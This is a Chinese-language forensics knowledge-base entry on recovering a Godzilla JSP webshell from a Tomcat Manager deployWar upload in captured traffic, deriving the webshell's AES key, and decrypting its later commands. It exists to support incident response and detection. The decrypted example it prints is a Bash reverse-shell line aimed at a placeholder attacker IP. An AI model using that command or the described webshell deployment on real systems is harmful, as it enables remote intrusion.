---
id: defense-forensics-deploywar-pcap-carve-godzilla-jsp-key-decrypt
title: Tomcat Manager 部署流量取证：从 deployWar multipart 还原 JSP 马取密钥并解密后续木马流量
type: scenario
domain: defense
path: defense/forensics
technique: deploywar-pcap-carve-jsp-key-decrypt
tags:
- forensics
- traffic-analysis
- pcap
- webshell
- godzilla
- java
- jsp
- war
- tomcat
- incident-response
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1113
  verified_at: '2026-12-13T03:44:06+08:00'
  notes: 已对照原文与7张图核对：图03为manager/html的deployWar multipart且body以PK开头，图04 JSP源码含xc与pass，图05解码出反弹shell命令，图02响应Date与源IP可复原时间线；正文与PoC一致，无比赛名与来源字段
url: /docs/defense/forensics/defense-forensics-deploywar-pcap-carve-godzilla-jsp-key-decrypt/
draft: false
kb_aliases:
- deployWar 流量提取木马
- WAR 部署流量还原 WebShell
- 从 pcap 提取哥斯拉密钥
- 部署请求里的 WAR 解包
- Tomcat 部署流量溯源
---

## 一句话结论

当哥斯拉 JSP 马是随 WAR 经 Tomcat Manager 部署进目标时，pcap 中部署请求的 multipart body 本身就是完整的 WAR（`PK\x03\x04` 开头）；把这段原始字节落盘解包，即可拿到 JSP 马源码，从源码里读出 `xc`/`pass` 后算出 `md5(pass+xc)` 作为 AES 密钥，再按哥斯拉协议逐包解密后续请求/响应，还原攻击者执行的命令（本例为 Bash 反弹 shell），全程无需访问服务器文件系统。

## 原理

- **部署 body 就是 WAR**：Tomcat Manager 的上传/部署接口以 `multipart/form-data` 接收 `deployWar` 字段，字段值即 WAR 的原始字节；WAR 本质是 ZIP（文件头 `50 4B 03 04`）。HTTP 明文流量中该段 body 完整保留，按字节另存即可解包。
- **马源码自带密钥**：哥斯拉 JSP 马内固定写有 `String xc = "<16 字节 AES key>"; String pass = "<参数名>"; String md5 = md5(pass + xc);`。解密不需要逆向算法，只需要这份源码。
- **哥斯拉标准 Java 协议**：请求参数值为 `URLEncode → Base64 → AES-128-ECB`；响应为 `MD5(pass+key)[:16] + Base64(AES(结果)) + MD5(pass+key)[16:]`（大写十六进制）；明文若以 `1f 8b` 开头还需 gunzip。ECB 无 IV、密钥固定，因此同一会话所有包都可离线解密。
- **为什么成立**：部署包（携带源码）与后续 C2 交互（加密命令）在同一份 pcap 里，源码就是密钥说明书；部署后马内固定 key 不会变化，除非攻击者重新部署。
- **定位技巧**：攻击者常先目录扫描，流量中绝大多数请求返回 404，只在真实后门路径上出现 200；再向该 JSP 之前的请求回溯，即可找到 `deployWar` 的 multipart 部署请求。

## 触发条件

- 有包含 Web 入侵过程的 pcap/HTTP 日志，且攻击者通过 Tomcat Manager 部署 WAR（`/manager/html/upload` 或 `/manager/text/deploy`）。
- 部署流量未经 TLS，或已取得 TLS 明文。
- 马为哥斯拉标准 Java 版本（固定 `xc`/`pass`）；魔改或动态 key 版本仍需以马源码实际逻辑为准。
- 仅用于授权取证与应急响应；解密出的字节码与命令只作证据，不应执行。

## 利用步骤

1. 在 Wireshark 里按 `http.response.code` 统计：大量 404 中唯一/少数返回 200 的动态脚本路径（如某 `xxx.jsp`）即后门路径；随后在其之前的请求里回溯部署动作。
2. 过滤 `http contains "deployWar"` 或按文件名搜 `.war`，找到 `Content-Disposition: form-data; name="deployWar"; filename="*.war"` 的 POST，追踪 TCP 流。
3. 从 multipart body 中截取 `PK\x03\x04` 到 boundary 之前的原始字节，另存为 `.war`（或 `.zip`），用 `unzip` 解包。
4. 打开 WAR 内的 JSP 马，记录 `xc`（16 字节 AES key）与 `pass`（请求参数名）；可先计算 `md5(pass+xc)` 与后续响应首尾 16 字节比对验证。
5. 用现成的哥斯拉流量解码器输入 key/password 与截获的请求/响应，或按脚本解密：请求 `URLDecode→Base64→AES-128-ECB→去填充(→gunzip)`；响应去掉首尾 MD5 框架后 `Base64→AES→去填充`。
6. 把各轮明文按时间排序，还原攻击者动作（如 `bash -i >& /dev/tcp/<攻击者IP>/<端口> 0>&1` 反弹 shell），并结合部署时间、源 IP、WAR 名与 JSP 路径形成完整时间线。

## PoC

```bash
# 1) Wireshark 显示过滤器：http contains "deployWar"
#    Follow > TCP Stream，Show data as Raw，截取 PK.. 到 boundary 前字节保存为 login.war
file login.war          # Zip archive data
unzip login.war -d war
# 在 war 内 JSP 马源码中读到：
#   String xc = "<16字节key>"; String pass = "<参数名>";
```

```python
import base64, gzip, hashlib, urllib.parse
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def dec(data: bytes, key: bytes) -> bytes:
    data = unpad(AES.new(key, AES.MODE_ECB).decrypt(data), 16)
    return gzip.decompress(data) if data[:2] == b"\x1f\x8b" else data

key, pass_name = b"<xc>", "<pass参数名>"          # 取自解包出的 JSP
req = dec(base64.b64decode(urllib.parse.unquote_plus("<pass 参数值>")), key)
marker = hashlib.md5(pass_name.encode() + key).hexdigest().upper()
body = "<响应体>"
if body.startswith(marker[:16]):
    body = body[16:-16]
resp = dec(base64.b64decode(body), key)
print(req, resp)
```

```text
# 本例解密后还原出的维持权限命令（示意，参数已脱敏）：
bash -i >& /dev/tcp/<攻击者IP>/<端口> 0>&1
```

说明：PoC 按哥斯拉标准 Java 协议与部署流量的通用格式整理，原文用现成解码器还原，未在本环境复跑；实际参数以解包出的 JSP 源码为准。

## 变体与关联

- **部署入口变体**：`/manager/html/upload`（表单上传）或 `/manager/text/deploy?path=...`（PUT，body 可能直接是 WAR 而不再有 multipart 包装，需按 `PK` 头识别）。
- **传输变体**：大 WAR 会被 TCP 分片，Wireshark Follow TCP Stream 已重组；经 TLS 时需先解 TLS；chunked 编码需先去掉分块头。
- **马变体**：非标准哥斯拉（EKP、自定义编码器）按源码实际解密逻辑处理；PHP/ASPX 马同样可从部署包/上传请求中的源码取 key。
- 关联：[[defense-forensics-godzilla-java-webshell-traffic-decode]]（拿到马文件后的标准 JAVA_AES_BASE64/RAW 协议细节）、[[web-java-component-tomcat-manager-basic-weak-auth-war-deploy]]（攻击侧：manager 弱口令 + WAR 部署）、[[defense-forensics-webshell-local-replay-eval-to-printf-traffic-decrypt]]（拿不到源码时的回放式解密思路）。
- 边界：pcap 缺失部署包、WAR 传输未完整重组、TLS 未解密、马使用动态 key 时，无法仅凭流量还原。

## 检测与防御

- 检测：`/manager/*` 出现 `POST .../upload` 或 PUT deploy；HTTP body 中出现 `deployWar` 与 `PK\x03\x04`；部署后新 context 路径下的 JSP 被高频 POST；响应呈 `^[0-9A-F]{16}[A-Za-z0-9+/=]+[0-9A-F]{16}$` 的哥斯拉特征。
- 防御：生产环境移除 `/manager`/`/host-manager`；manager 账户强口令并限制来源 IP；非必要不开放 WAR 部署；对 `webapps/` 新目录与 JSP 文件做完整性审计；Web 目录最小权限、禁止随意写 JSP。
